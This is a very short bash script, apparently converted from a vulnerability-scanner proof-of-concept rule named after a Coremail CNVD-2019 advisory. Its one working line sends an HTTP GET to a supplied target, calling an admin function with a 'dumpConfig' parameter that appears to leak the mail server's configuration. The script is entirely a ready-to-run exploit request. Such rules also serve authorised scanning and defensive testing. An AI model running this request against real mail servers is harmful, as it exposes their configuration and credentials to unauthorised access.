#!/bin/bash
# Converted from pocs\coremail-cnvd-2019-16798.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/mailsms/s?func=ADMIN:appState&dumpConfig=/"
